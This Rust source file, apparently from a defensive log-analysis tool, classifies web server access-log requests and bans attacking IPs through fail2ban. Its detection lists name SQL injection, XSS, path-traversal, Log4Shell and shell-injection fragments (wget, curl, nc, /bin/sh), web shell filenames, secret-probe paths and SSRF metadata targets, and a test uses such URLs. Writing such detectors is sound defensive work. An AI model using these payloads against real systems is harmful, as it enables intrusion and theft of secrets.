//! Attacks on a website, read from an nginx or Apache access log in the
//! common or combined format. Per source IP it counts:
//!
//! - attack requests: SQL injection, XSS, path traversal, command/code
//!   injection (incl. Log4Shell), probes for secrets (`/.env`, `/.git/`, …)
//!   and known scanner user agents;
//! - login attempts: POSTs to a login path (brute force, credential stuffing);
//! - error responses: 400/404 bursts from content discovery;
//! - web shells: a script in an upload directory (or a known shell name)
//!   that answers 2xx means one is live, and bans on the first request;
//! - bursts: non-asset requests per IP in 10 s, the machine-speed pacing of
//!   automated and AI-driven attack tools, which change user agents first.
//!
//! Reports by default; `--enforce` bans through fail2ban, `--follow` reacts
//! live. Matching is on the URL-decoded, lower-cased request line, so it
//! catches common payloads, not every obfuscation: put a WAF in front for
//! that (see the README).

use std::collections::{BTreeMap, HashMap, VecDeque};
use std::fs;
use std::net::IpAddr;
use std::path::Path;
use std::time::Duration;

use anyhow::{Context, Result};
use serde::Serialize;

use crate::{enforce, follow, notify};

#[derive(Debug, PartialEq)]
pub struct Req {
    pub ip: IpAddr,
    pub method: String,
    pub target: String,
    pub status: u16,
    pub ua: String,
    /// Seconds from the log's `[08/Dec/2026:01:00:00 +0000]`, if present.
    pub ts: Option<i64>,
}

const MONTHS: [&str; 12] = [
    "jan", "feb", "mar", "apr", "may", "jun", "jul", "aug", "sep", "oct", "nov", "dec",
];

/// Days since 1970-01-01 of a proleptic Gregorian date.
pub(crate) fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + doe - 719_468
}

/// `[dd/Mon/yyyy:HH:MM:SS +zzzz]` as Unix seconds.
fn parse_ts(line: &str) -> Option<i64> {
    let s = &line[line.find('[')? + 1..];
    let s = &s[..s.find(']')?];
    let (dt, tz) = s.split_once(' ').unwrap_or((s, "+0000"));
    let mut it = dt.split(['/', ':']);
    let d: i64 = it.next()?.parse().ok()?;
    let mon = it.next()?.to_ascii_lowercase();
    let m = MONTHS.iter().position(|x| *x == mon)? as i64 + 1;
    let y: i64 = it.next()?.parse().ok()?;
    let (h, mi, se): (i64, i64, i64) = (
        it.next()?.parse().ok()?,
        it.next()?.parse().ok()?,
        it.next()?.parse().ok()?,
    );
    let mut t = days_from_civil(y, m, d) * 86_400 + h * 3600 + mi * 60 + se;
    if tz.len() == 5 {
        let sign = if tz.starts_with('-') { -1 } else { 1 };
        let hh: i64 = tz[1..3].parse().ok()?;
        let mm: i64 = tz[3..5].parse().ok()?;
        t -= sign * (hh * 3600 + mm * 60);
    }
    Some(t)
}

/// One access-log line in common/combined format.
pub fn parse_line(line: &str) -> Option<Req> {
    let Some(ip) = line
        .split_whitespace()
        .next()
        .and_then(|t| t.parse::<IpAddr>().ok())
    else {
        return parse_ast_line(line);
    };
    let q1 = line.find('"')?;
    // The request may contain escaped quotes; it ends at `" <status> `.
    let after_q1 = &line[q1 + 1..];
    let mut end = None;
    for (i, _) in after_q1.match_indices("\" ") {
        let rest = &after_q1[i + 2..];
        let code = rest.split_whitespace().next().unwrap_or("");
        if code.len() == 3 && code.bytes().all(|b| b.is_ascii_digit()) {
            end = Some(i);
            break;
        }
    }
    let end = end?;
    let request = &after_q1[..end];
    let rest = &after_q1[end + 2..];
    let status: u16 = rest.split_whitespace().next()?.parse().ok()?;
    let mut parts = request.splitn(3, ' ');
    let method = parts.next().unwrap_or("").to_string();
    let target = parts.next().unwrap_or("").to_string();
    // User agent: the last quoted field, if the line has one after status.
    let ua = rest
        .rsplit_once('"')
        .and_then(|(head, _)| head.rsplit_once('"'))
        .map(|(_, ua)| ua.to_string())
        .unwrap_or_default();
    Some(Req {
        ip,
        method,
        target,
        status,
        ua,
        ts: parse_ts(line),
    })
}

fn days_in_month(y: i64, m: i64) -> i64 {
    match m {
        1 | 3 | 5 | 7 | 8 | 10 | 12 => 31,
        4 | 6 | 9 | 11 => 30,
        2 => {
            if (y % 4 == 0 && y % 100 != 0) || y % 400 == 0 {
                29
            } else {
                28
            }
        }
        _ => 0,
    }
}

/// Parses an ISO-8601 / RFC3339 timestamp (e.g. `2026-12-12T15:00:00.123456+00:00`
/// or `2026-12-12T15:00:00Z`) into Unix epoch seconds.
pub(crate) fn parse_rfc3339(s: &str) -> Option<i64> {
    let b = s.as_bytes();
    if b.len() < 20
        || b[4] != b'-'
        || b[7] != b'-'
        || !matches!(b[10], b'T' | b't')
        || b[13] != b':'
        || b[16] != b':'
    {
        return None;
    }
    let y: i64 = s.get(0..4)?.parse().ok()?;
    let m: i64 = s.get(5..7)?.parse().ok()?;
    let d: i64 = s.get(8..10)?.parse().ok()?;
    let h: i64 = s.get(11..13)?.parse().ok()?;
    let mi: i64 = s.get(14..16)?.parse().ok()?;
    let se: i64 = s.get(17..19)?.parse().ok()?;
    if !(1..=12).contains(&m)
        || d < 1
        || d > days_in_month(y, m)
        || !(0..=23).contains(&h)
        || !(0..=59).contains(&mi)
        || !(0..=60).contains(&se)
    {
        return None;
    }

    let mut rest = &s[19..];
    if let Some(after_dot) = rest.strip_prefix('.') {
        let digits = after_dot.bytes().take_while(|c| c.is_ascii_digit()).count();
        if digits == 0 {
            return None;
        }
        rest = &after_dot[digits..];
    }

    let offset_secs = if rest.eq_ignore_ascii_case("z") {
        0i64
    } else {
        let sign = rest.as_bytes().first().and_then(|&c| match c {
            b'+' => Some(1i64),
            b'-' => Some(-1i64),
            _ => None,
        })?;
        let off = &rest[1..];
        let (oh_s, om_s) = if off.len() == 5 && off.as_bytes()[2] == b':' {
            (&off[0..2], &off[3..5])
        } else if off.len() == 4 {
            (&off[0..2], &off[2..4])
        } else {
            return None;
        };
        let oh: i64 = oh_s.parse().ok()?;
        let om: i64 = om_s.parse().ok()?;
        if !(0..=23).contains(&oh) || !(0..=59).contains(&om) {
            return None;
        }
        sign * (oh * 3600 + om * 60)
    };

    Some(days_from_civil(y, m, d) * 86_400 + h * 3600 + mi * 60 + se.min(59) - offset_secs)
}

/// Parses AST-style request logs:
/// `<iso-ts> <ip|-> <METHOD> <TARGET> [status=<code>] ua="..." ...`.
fn parse_ast_line(line: &str) -> Option<Req> {
    let mut parts = line.split_whitespace();
    let ts_tok = parts.next()?;
    if ts_tok.len() < 10 || !ts_tok.as_bytes()[0..4].iter().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let ts = parse_rfc3339(ts_tok);
    let ip_tok = parts.next()?;
    let ip: IpAddr = if ip_tok == "-" {
        "127.0.0.1".parse().ok()?
    } else {
        ip_tok.parse().ok()?
    };
    let method = parts.next()?;
    if !matches!(
        method,
        "GET" | "POST" | "PUT" | "DELETE" | "HEAD" | "PATCH" | "OPTIONS"
    ) {
        return None;
    }
    let target = parts.next()?.to_string();
    let mut status = 200u16;
    for tok in parts {
        if tok.starts_with("ua=") || tok.starts_with("body=") || tok.starts_with("flags=") {
            break;
        }
        if let Some(code_str) = tok.strip_prefix("status=")
            && let Ok(code) = code_str.parse::<u16>()
        {
            status = code;
            break;
        }
    }
    let ua = line
        .split_once("ua=\"")
        .and_then(|(_, rest)| rest.split_once('"'))
        .map(|(u, _)| u.to_string())
        .unwrap_or_default();
    Some(Req {
        ip,
        method: method.to_string(),
        target,
        status,
        ua,
        ts,
    })
}

fn hex(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

pub(crate) fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'%' if i + 2 < b.len() => {
                if let (Some(h), Some(l)) = (hex(b[i + 1]), hex(b[i + 2])) {
                    out.push(h << 4 | l);
                    i += 3;
                    continue;
                }
                out.push(b'%');
            }
            b'+' => out.push(b' '),
            // nginx escapes bytes in the log as \xHH.
            b'\\' if i + 3 < b.len() && b[i + 1] == b'x' => {
                if let (Some(h), Some(l)) = (hex(b[i + 2]), hex(b[i + 3])) {
                    out.push(h << 4 | l);
                    i += 4;
                    continue;
                }
                out.push(b'\\');
            }
            c => out.push(c),
        }
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Decoded twice (double encoding), lower-cased, SQL comments as spaces,
/// whitespace collapsed.
fn normalize(target: &str) -> String {
    let once = percent_decode(target);
    let twice = percent_decode(&once);
    let lower = twice.to_lowercase().replace("/**/", " ");
    lower.split_whitespace().collect::<Vec<_>>().join(" ")
}

const SQLI: &[&str] = &[
    "union select",
    "union all select",
    "' or '1'='1",
    "' or 1=1",
    "\" or 1=1",
    "or 1=1--",
    "' and 1=1",
    "sleep(",
    "pg_sleep(",
    "benchmark(",
    "waitfor delay",
    "information_schema",
    "load_file(",
    "into outfile",
    "xp_cmdshell",
    "extractvalue(",
    "updatexml(",
    "@@version",
];
const XSS: &[&str] = &[
    "<script",
    "javascript:",
    "onerror=",
    "onload=",
    "<svg",
    "<iframe",
    "alert(",
    "document.cookie",
];
const TRAVERSAL: &[&str] = &[
    "../",
    "..\\",
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/",
    "c:\\windows",
    "win.ini",
    "boot.ini",
];
const INJECTION: &[&str] = &[
    "${jndi:",
    "${env:",
    ";wget ",
    ";curl ",
    "|wget ",
    "|curl ",
    ";id",
    "|id",
    "&&id",
    ";uname",
    ";nc ",
    "|nc ",
    ";sh ",
    "|sh ",
    ";bash",
    "|bash",
    "{{7*7}}",
    "{{exec(",
    "{{read(",
    "${7*7}",
    "#{7*7}",
    "$(",
    "/bin/sh",
    "/bin/bash",
    "cmd.exe",
    "powershell",
    "<?php",
    "base64_decode(",
    "phpinfo(",
    "eval(",
    "() {",
];
/// Paths a normal visitor never asks for.
const PROBE: &[&str] = &[
    "/.env",
    "/.git/",
    "/.git/config",
    "/.svn/",
    "/.hg/",
    "/.aws/",
    "/.ssh/",
    "/.docker",
    "/.vscode/",
    "/.ds_store",
    "/.htpasswd",
    "/.htaccess",
    "/id_rsa",
    "/wp-config.php",
    "/config.php.bak",
    "/phpmyadmin",
    "/pma/",
    "/adminer",
    "/server-status",
    "/actuator/",
    "/vendor/phpunit",
    "/cgi-bin/",
    "/boaform",
    "/hnap1",
    "/backup.zip",
    "/backup.sql",
    "/dump.sql",
    "/database.sql",
];
/// API documentation, debug, and cloud-admin paths harvested by autonomous
/// agents (such as ARTEX) before chaining exploits.
const API_RECON: &[&str] = &[
    "/openapi.json",
    "/openapi.yaml",
    "/swagger.json",
    "/swagger.yaml",
    "/swagger-ui",
    "/v2/api-docs",
    "/v3/api-docs",
    "/api-docs",
    "/graphql",
    "/graphiql",
    "/debug/pprof",
    "/debug/vars",
    "/metrics",
    "/kudu",
    "/api/vfs/",
    "/api/command",
];
const SCANNERS: &[&str] = &[
    "sqlmap",
    "nikto",
    "nuclei",
    "masscan",
    "zgrab",
    "gobuster",
    "dirbuster",
    "wpscan",
    "nmap",
    "acunetix",
    "nessus",
    "openvas",
    "wfuzz",
    "ffuf",
    "feroxbuster",
    "jaeles",
    "artex",
    "apex",
    "scopeweaver",
    "cyberstrike",
    "norma",
    "httpx",
    "katana",
    "dalfox",
    "subfinder",
    "amass",
    "hydra",
    "medusa",
    "burp",
];

pub const DEFAULT_LOGIN_PATHS: &[&str] = &[
    "/login",
    "/signin",
    "/sign-in",
    "/wp-login.php",
    "/xmlrpc.php",
    "/user/login",
    "/admin/login",
    "/api/login",
    "/auth/login",
    "/account/login",
];

/// Directories where users upload files. A script answering from one is a
/// web shell. Kept to places that hold uploads only, so a plugin's own PHP
/// isn't mistaken for one; add yours with `--upload-dir`.
pub const DEFAULT_UPLOAD_DIRS: &[&str] =
    &["/uploads/", "/userfiles/", "/sites/default/files/", "/tmp/"];

/// Extensions a web server may execute.
pub const SCRIPT_EXTS: &[&str] = &[
    "php", "phtml", "php3", "php4", "php5", "php7", "php8", "phar", "jsp", "jspx", "asp", "aspx",
    "ashx", "asmx", "cgi", "pl", "sh", "py", "rb",
];

/// File names of well-known web shells, wherever they are.
const SHELL_NAMES: &[&str] = &[
    "c99.php",
    "c100.php",
    "r57.php",
    "wso.php",
    "wso2.php",
    "b374k.php",
    "alfa.php",
    "alfashell.php",
    "indoxploit.php",
    "webshell.php",
    "shell.php",
    "cmd.php",
    "cmd.jsp",
    "cmd.aspx",
];

const ASSET_EXTS: &[&str] = &[
    "css", "js", "mjs", "map", "png", "jpg", "jpeg", "gif", "svg", "webp", "avif", "ico", "woff",
    "woff2", "ttf", "eot", "otf", "mp4", "webm", "mp3", "txt", "xml",
];

/// Seconds over which `burst` counts requests.
pub const BURST_SECS: u64 = 10;

fn ext(segment: &str) -> &str {
    segment.rsplit_once('.').map_or("", |(_, e)| e)
}

/// The decoded, lower-cased path without query.
fn norm_path(target: &str) -> String {
    normalize(target)
        .split(['?', '#'])
        .next()
        .unwrap_or("")
        .to_string()
}

pub fn is_asset(path: &str) -> bool {
    let last = path.rsplit('/').next().unwrap_or("");
    ASSET_EXTS.contains(&ext(last))
}

/// A path that runs a script from an upload directory (including PATH_INFO
/// like `/uploads/x.php/y`), or names a known web shell.
pub fn is_shell_path(path: &str, upload_dirs: &[String]) -> bool {
    let segs: Vec<&str> = path.split('/').collect();
    if segs.iter().any(|s| SHELL_NAMES.contains(s)) {
        return true;
    }
    upload_dirs.iter().any(|d| {
        path.find(d.as_str()).is_some_and(|i| {
            path[i + d.len()..]
                .split('/')
                .any(|s| SCRIPT_EXTS.contains(&ext(s)))
        })
    })
}

/// What web-watch looks for beyond the built-in patterns.
pub struct Rules {
    pub login_paths: Vec<String>,
    pub upload_dirs: Vec<String>,
    pub honeypot_paths: Vec<String>,
}

/// `/x` and `x/` both become `/x/`, lower-cased.
pub fn dir_pattern(d: &str) -> String {
    format!("/{}/", d.trim_matches('/').to_lowercase())
}

/// Normalizes a single path (leading slash, no trailing slash, lower-cased).
pub fn path_pattern(p: &str) -> String {
    let trimmed = p.trim().trim_end_matches('/').to_lowercase();
    if trimmed.starts_with('/') {
        trimmed
    } else {
        format!("/{trimmed}")
    }
}

pub const DEFAULT_HONEY_PROMPTS: &[&str] = &[
    "/.well-known/ai-agent-instructions.txt",
    "/admin-backup.env",
    "/api/v1/internal/debug-token",
    "/.git/config",
];

impl Rules {
    /// Empty lists mean the defaults (honeypots default to none).
    #[allow(dead_code)]
    pub fn new(login_paths: Vec<String>, upload_dirs: Vec<String>) -> Rules {
        Self::with_honeypots(login_paths, upload_dirs, vec![])
    }

    #[allow(dead_code)]
    pub fn with_honeypots(
        login_paths: Vec<String>,
        upload_dirs: Vec<String>,
        honeypot_paths: Vec<String>,
    ) -> Rules {
        Self::with_deception(login_paths, upload_dirs, honeypot_paths, false)
    }

    pub fn with_deception(
        login_paths: Vec<String>,
        upload_dirs: Vec<String>,
        mut honeypot_paths: Vec<String>,
        honey_prompts: bool,
    ) -> Rules {
        if honey_prompts {
            honeypot_paths.extend(DEFAULT_HONEY_PROMPTS.iter().map(|s| s.to_string()));
        }
        let login_paths = if login_paths.is_empty() {
            DEFAULT_LOGIN_PATHS.iter().map(|s| s.to_string()).collect()
        } else {
            login_paths
        };
        let upload_dirs = if upload_dirs.is_empty() {
            DEFAULT_UPLOAD_DIRS.iter().map(|s| s.to_string()).collect()
        } else {
            upload_dirs.iter().map(|d| dir_pattern(d)).collect()
        };
        let honeypot_paths = honeypot_paths
            .into_iter()
            .filter(|p| !p.trim().is_empty())
            .map(|p| path_pattern(&p))
            .collect();
        Rules {
            login_paths,
            upload_dirs,
            honeypot_paths,
        }
    }
}

/// What one request looks like. Several kinds can match one request; the
/// first attack kind is reported.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum Kind {
    Webshell,
    Honeypot,
    Sqli,
    Xss,
    Traversal,
    Injection,
    Ssrf,
    Probe,
    ApiRecon,
    Scanner,
    Login,
    AuthError,
    Error,
}

impl Kind {
    pub fn name(self) -> &'static str {
        match self {
            Kind::Webshell => "webshell",
            Kind::Honeypot => "honeypot",
            Kind::Sqli => "sqli",
            Kind::Xss => "xss",
            Kind::Traversal => "traversal",
            Kind::Injection => "injection",
            Kind::Ssrf => "ssrf",
            Kind::Probe => "probe",
            Kind::ApiRecon => "api-recon",
            Kind::Scanner => "scanner",
            Kind::Login => "login",
            Kind::AuthError => "auth-error",
            Kind::Error => "error",
        }
    }

    /// The counter a kind adds to.
    fn bucket(self) -> &'static str {
        match self {
            Kind::Webshell => "webshell",
            Kind::Honeypot => "honeypot",
            Kind::Login => "login",
            Kind::AuthError => "auth",
            Kind::Error => "error",
            _ => "attack",
        }
    }
}

fn any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

const SSRF_METADATA: &[&str] = &[
    "169.254.169.254",
    "169.254.170.2",
    "metadata.google.internal",
    "metadata.goog",
    "100.100.100.200",
];

const SSRF_SCHEMES: &[&str] = &["file://", "gopher://", "dict://", "php://", "ldap://"];

const SSRF_LOOPBACK: &[&str] = &["://127.0.0.1", "://localhost", "://[::1]", "://0.0.0.0"];

fn is_ssrf(normalized_target: &str) -> bool {
    let Some((_, query)) = normalized_target.split_once('?') else {
        return false;
    };
    let query = query.split('#').next().unwrap_or("");
    if any(query, SSRF_METADATA) || any(query, SSRF_SCHEMES) {
        return true;
    }
    let is_oauth_redirect = query.contains("redirect_uri=") || query.contains("callback=");
    !is_oauth_redirect && any(query, SSRF_LOOPBACK)
}

pub fn classify(r: &Req, rules: &Rules) -> Vec<Kind> {
    let mut kinds = Vec::new();
    let t = normalize(&r.target);
    let path = t.split(['?', '#']).next().unwrap_or("");
    let ua = r.ua.to_lowercase();
    // A shell that answers is live; one that doesn't is someone looking.
    let shell = is_shell_path(path, &rules.upload_dirs);
    if shell && (200..300).contains(&r.status) {
        kinds.push(Kind::Webshell);
    }
    let clean_path = path.trim_end_matches('/');
    if rules
        .honeypot_paths
        .iter()
        .any(|h| clean_path == h || path.starts_with(&format!("{h}/")))
    {
        kinds.push(Kind::Honeypot);
    }
    if any(&t, SQLI) {
        kinds.push(Kind::Sqli);
    }
    if any(&t, XSS) {
        kinds.push(Kind::Xss);
    }
    if any(&t, TRAVERSAL) {
        kinds.push(Kind::Traversal);
    }
    if any(&t, INJECTION) || any(&ua, &["${jndi:", "() {"]) {
        kinds.push(Kind::Injection);
    }
    if is_ssrf(&t) {
        kinds.push(Kind::Ssrf);
    }
    if (shell && !(200..300).contains(&r.status))
        || PROBE
            .iter()
            .any(|p| path.starts_with(p) || path.ends_with(p.trim_end_matches('/')))
    {
        kinds.push(Kind::Probe);
    }
    if API_RECON
        .iter()
        .any(|p| path.starts_with(p) || clean_path == p.trim_end_matches('/'))
    {
        kinds.push(Kind::ApiRecon);
    }
    if any(&ua, SCANNERS) {
        kinds.push(Kind::Scanner);
    }
    if r.method.eq_ignore_ascii_case("POST")
        && rules
            .login_paths
            .iter()
            .any(|l| clean_path == l.trim_end_matches('/'))
    {
        kinds.push(Kind::Login);
    }
    if matches!(r.status, 401 | 403) {
        kinds.push(Kind::AuthError);
    }
    if matches!(r.status, 400 | 404) {
        kinds.push(Kind::Error);
    }
    kinds
}

#[derive(Debug, Clone, Copy)]
pub struct Thresholds {
    pub attack: usize,
    pub login: usize,
    pub auth: usize,
    pub error: usize,
    /// Non-asset requests in `BURST_SECS`.
    pub burst: usize,
}

impl Thresholds {
    pub const DEFAULT: Thresholds = Thresholds {
        attack: 3,
        login: 10,
        auth: 20,
        error: 50,
        burst: 50,
    };

    /// Stricter preset tuned for autonomous AI attack agents (e.g. ARTEX).
    pub const STRICT_AI: Thresholds = Thresholds {
        attack: 1,
        login: 5,
        auth: 10,
        error: 15,
        burst: 20,
    };

    fn of(&self, bucket: &str) -> usize {
        match bucket {
            "webshell" | "honeypot" => 1,
            "login" => self.login,
            "auth" => self.auth,
            "error" => self.error,
            "burst" => self.burst,
            _ => self.attack,
        }
        .max(1)
    }
}

const SECRET_PARAMS: &[&str] = &[
    "token", "key", "pass", "secret", "auth", "session", "sig", "code", "jwt",
];

/// A request target safe to print: values of secret-looking query
/// parameters masked, at most 120 characters.
/// The query part names a secret, also when its key, `=` or `&` is
/// percent-encoded (`t%6Fken=…`, `a=1%26token=…`): decoded until it stops
/// changing, as a reader of the sample would decode it.
fn secret_param(kv: &str) -> bool {
    let mut d = kv.to_string();
    for _ in 0..4 {
        let next = percent_decode(&d);
        if next == d {
            break;
        }
        d = next;
    }
    d.split('&').any(|part| {
        let k = part.split('=').next().unwrap_or("").to_lowercase();
        part.contains('=') && SECRET_PARAMS.iter().any(|s| k.contains(s))
    })
}

fn sample(target: &str) -> String {
    let masked = match target.split_once('?') {
        None => target.to_string(),
        Some((path, query)) => {
            let q: Vec<String> = query
                .split('&')
                .map(|kv| {
                    if !secret_param(kv) {
                        kv.to_string()
                    } else if let Some((k, _)) = kv.split_once('=') {
                        format!("{k}=***")
                    } else {
                        "***".to_string()
                    }
                })
                .collect();
            format!("{path}?{}", q.join("&"))
        }
    };
    if masked.chars().count() > 120 {
        format!("{}…", masked.chars().take(119).collect::<String>())
    } else {
        masked
    }
}

#[derive(Serialize, Debug, Default)]
pub struct Offender {
    pub ip: String,
    pub requests: usize,
    pub attack: usize,
    pub login: usize,
    pub auth: usize,
    pub error: usize,
    /// Requests to a live script in an upload dir (or a known shell name).
    pub webshell: usize,
    /// Requests to configured decoy/honeypot paths (threshold 1).
    pub honeypot: usize,
    /// Most non-asset requests in any `BURST_SECS` window.
    pub burst: usize,
    /// Paths of live web shells this IP used: investigate the files.
    pub shells: Vec<String>,
    /// Decoy/honeypot paths this IP touched.
    pub honeypots: Vec<String>,
    /// Count per kind, e.g. {"sqli": 4, "probe": 2}.
    pub kinds: BTreeMap<&'static str, usize>,
    /// Up to 3 attack requests, secrets masked.
    pub samples: Vec<String>,
}

impl Offender {
    pub(crate) fn reason(&self, t: Thresholds) -> String {
        let mut kinds: Vec<String> = self.kinds.iter().map(|(k, n)| format!("{k} {n}")).collect();
        if self.burst >= t.of("burst") {
            kinds.push(format!("burst {}/{BURST_SECS}s", self.burst));
        }
        kinds.join(", ")
    }
}

/// IPs over any threshold in a whole log, worst first.
pub fn offenders(log: &str, t: Thresholds, rules: &Rules) -> Vec<Offender> {
    let mut by_ip: BTreeMap<IpAddr, Offender> = BTreeMap::new();
    let mut recent: HashMap<IpAddr, VecDeque<i64>> = HashMap::new();
    for line in log.lines() {
        let Some(r) = parse_line(line) else { continue };
        let o = by_ip.entry(r.ip).or_default();
        o.requests += 1;
        let kinds = classify(&r, rules);
        let mut is_attack = false;
        for k in &kinds {
            *o.kinds.entry(k.name()).or_default() += 1;
            match k.bucket() {
                "webshell" => {
                    o.webshell += 1;
                    let p = sample(&norm_path(&r.target));
                    if o.shells.len() < 5 && !o.shells.contains(&p) {
                        o.shells.push(p);
                    }
                }
                "honeypot" => {
                    o.honeypot += 1;
                    let p = sample(&norm_path(&r.target));
                    if o.honeypots.len() < 5 && !o.honeypots.contains(&p) {
                        o.honeypots.push(p);
                    }
                }
                "login" => o.login += 1,
                "auth" => o.auth += 1,
                "error" => o.error += 1,
                _ => is_attack = true,
            }
        }
        if is_attack {
            o.attack += 1;
            let smp = sample(&r.target);
            if o.samples.len() < 3 && !o.samples.contains(&smp) {
                o.samples.push(smp);
            }
        }
        if let Some(ts) = r.ts
            && !is_asset(&norm_path(&r.target))
        {
            let q = recent.entry(r.ip).or_default();
            q.push_back(ts);
            while q.front().is_some_and(|f| ts - f >= BURST_SECS as i64) {
                q.pop_front();
            }
            o.burst = o.burst.max(q.len());
        }
    }
    let mut out: Vec<Offender> = by_ip
        .into_iter()
        .filter(|(_, o)| {
            o.webshell >= t.of("webshell")
                || o.honeypot >= t.of("honeypot")
                || o.attack >= t.of("attack")
                || o.login >= t.of("login")
                || o.auth >= t.of("auth")
                || o.error >= t.of("error")
                || o.burst >= t.of("burst")
        })
        .map(|(ip, mut o)| {
            o.ip = ip.to_string();
            o
        })
        .collect();
    out.sort_by(|a, b| {
        (
            b.webshell, b.honeypot, b.attack, b.login, b.auth, b.error, b.burst,
        )
            .cmp(&(
                a.webshell, a.honeypot, a.attack, a.login, a.auth, a.error, a.burst,
            ))
            .then(a.ip.cmp(&b.ip))
    });
    out
}

const SHELL_ADVICE: &str = "a script in an upload directory answered: a web shell may be live. \
Check the files with `redguard webshell-scan <web root>` and look for how they got there.";

pub fn run(
    log: &Path,
    t: Thresholds,
    rules: &Rules,
    json: bool,
    jail: &str,
    opts: &enforce::Opts,
    webhook: Option<&str>,
) -> Result<u8> {
    if let Some(u) = webhook {
        notify::validate(u)?;
    }
    let bytes = fs::read(log).with_context(|| format!("reading {}", log.display()))?;
    let text = String::from_utf8_lossy(&bytes);
    let found = offenders(&text, t, rules);
    if json {
        println!("{}", serde_json::to_string_pretty(&found)?);
    } else if found.is_empty() {
        println!("no attacking IP found in {}", log.display());
    } else {
        for o in &found {
            println!("{:<40} {:>6} requests  {}", o.ip, o.requests, o.reason(t));
            for s in &o.shells {
                println!("    CRITICAL {s}");
            }
            for h in &o.honeypots {
                println!("    HONEYPOT {h}");
            }
            for s in &o.samples {
                println!("    {s}");
            }
        }
        if found.iter().any(|o| !o.shells.is_empty()) {
            println!("\nCRITICAL: {SHELL_ADVICE}");
        }
        if !opts.enforce {
            println!(
                "\nTo ban through fail2ban: rerun with --enforce (try --dry-run first), or e.g.:"
            );
            for o in found.iter().take(5) {
                println!("  sudo redguard ban --jail {jail} {}", o.ip);
            }
        }
    }
    let mut code = u8::from(!found.is_empty());
    if !found.is_empty() {
        for o in &found {
            let sev = if o.webshell > 0 || o.honeypot > 0 {
                "critical"
            } else {
                "high"
            };
            notify::send(
                webhook,
                "web-watch",
                sev,
                &o.ip,
                &format!("web: {}", o.reason(t)),
                opts.enforce,
                opts.dry_run,
            );
        }
    }
    if opts.enforce && !found.is_empty() {
        let list: Vec<(String, String)> = found
            .iter()
            .map(|o| (o.ip.clone(), format!("web: {}", o.reason(t))))
            .collect();
        code = code.max(enforce::ban_ips(&list, jail, opts, &mut enforce::System)?);
    }
    Ok(code)
}

/// Live mode: act on an IP the moment one of its counters reaches its
/// threshold within `window`.
#[allow(clippy::too_many_arguments)]
pub fn follow(
    log: &Path,
    t: Thresholds,
    rules: &Rules,
    window: Duration,
    json: bool,
    jail: &str,
    opts: &enforce::Opts,
    webhook: Option<&str>,
) -> Result<u8> {
    if let Some(u) = webhook {
        notify::validate(u)?;
    }
    if opts.enforce {
        enforce::preflight(opts)?;
    }
    let mut w = follow::Window::new(window);
    let mut bursts = follow::Window::new(Duration::from_secs(BURST_SECS));
    let secs = window.as_secs();
    let exe_path = std::env::current_exe().ok();
    let exe_sha256 = exe_path
        .as_deref()
        .and_then(|p| crate::self_check::sha256_file(p).ok());
    let mut last_self_check = std::time::Instant::now();
    follow::run(log, |line, now| {
        if let (Some(ep), Some(expected)) = (exe_path.as_deref(), exe_sha256.as_deref())
            && now.duration_since(last_self_check) >= Duration::from_secs(60)
        {
            last_self_check = now;
            if let Ok(actual) = crate::self_check::sha256_file(ep)
                && actual != expected
            {
                let msg = format!("binary modified on disk (expected {expected}, got {actual})");
                eprintln!("ALERT     self-check: {msg}");
                notify::send(
                    webhook,
                    "self-check",
                    "critical",
                    &ep.display().to_string(),
                    &msg,
                    opts.enforce,
                    opts.dry_run,
                );
            }
        }
        let Some(r) = parse_line(line) else {
            return Ok(());
        };
        let kinds = classify(&r, rules);
        // One hit per bucket per request, named by its first kind.
        let mut done: Vec<&str> = Vec::new();
        for k in kinds {
            let bucket = k.bucket();
            if done.contains(&bucket) {
                continue;
            }
            done.push(bucket);
            let n = w.hit(r.ip, bucket, now);
            if n >= t.of(bucket) && w.first_action(r.ip, now) {
                let reason = if k == Kind::Webshell {
                    let p = sample(&norm_path(&r.target));
                    eprintln!("CRITICAL  {p}: {SHELL_ADVICE}");
                    format!("web: CRITICAL live web shell {p} answered {}", r.status)
                } else if k == Kind::Honeypot {
                    let p = sample(&norm_path(&r.target));
                    format!("web: CRITICAL honeypot path {p} touched")
                } else {
                    format!(
                        "web: {n} {bucket} requests in {secs}s (last: {} {})",
                        k.name(),
                        sample(&r.target)
                    )
                };
                follow::alert("web-watch", r.ip, &reason, json, jail, opts, webhook)?;
                return Ok(());
            }
        }
        if !is_asset(&norm_path(&r.target)) {
            let n = bursts.hit(r.ip, "burst", now);
            if n >= t.of("burst") && w.first_action(r.ip, now) {
                let reason = format!("web: burst of {n} requests in {BURST_SECS}s (machine speed)");
                follow::alert("web-watch", r.ip, &reason, json, jail, opts, webhook)?;
            }
        }
        Ok(())
    })
}

#[cfg(test)]
mod tests {
    #[test]
    fn ssrf_detects_metadata_schemes_and_loopback_without_oauth_fp() {
        let rules = super::Rules::new(vec![], vec![]);
        let req = |target: &str| super::Req {
            ip: "198.51.100.9".parse().unwrap(),
            ts: Some(0),
            method: "GET".into(),
            target: target.into(),
            status: 200,
            ua: "Mozilla/5.0".into(),
        };
        assert!(
            super::classify(
                &req("/api/fetch?url=http://169.254.169.254/latest/meta-data/"),
                &rules
            )
            .contains(&super::Kind::Ssrf)
        );
        assert!(
            super::classify(&req("/api/fetch?url=file:///etc/passwd"), &rules)
                .contains(&super::Kind::Ssrf)
        );
        assert!(
            super::classify(
                &req("/api/fetch?url=http://localhost:3000/admin-backup"),
                &rules
            )
            .contains(&super::Kind::Ssrf)
        );
        assert!(
            !super::classify(
                &req("/oauth/authorize?redirect_uri=http://localhost:3000/cb"),
                &rules
            )
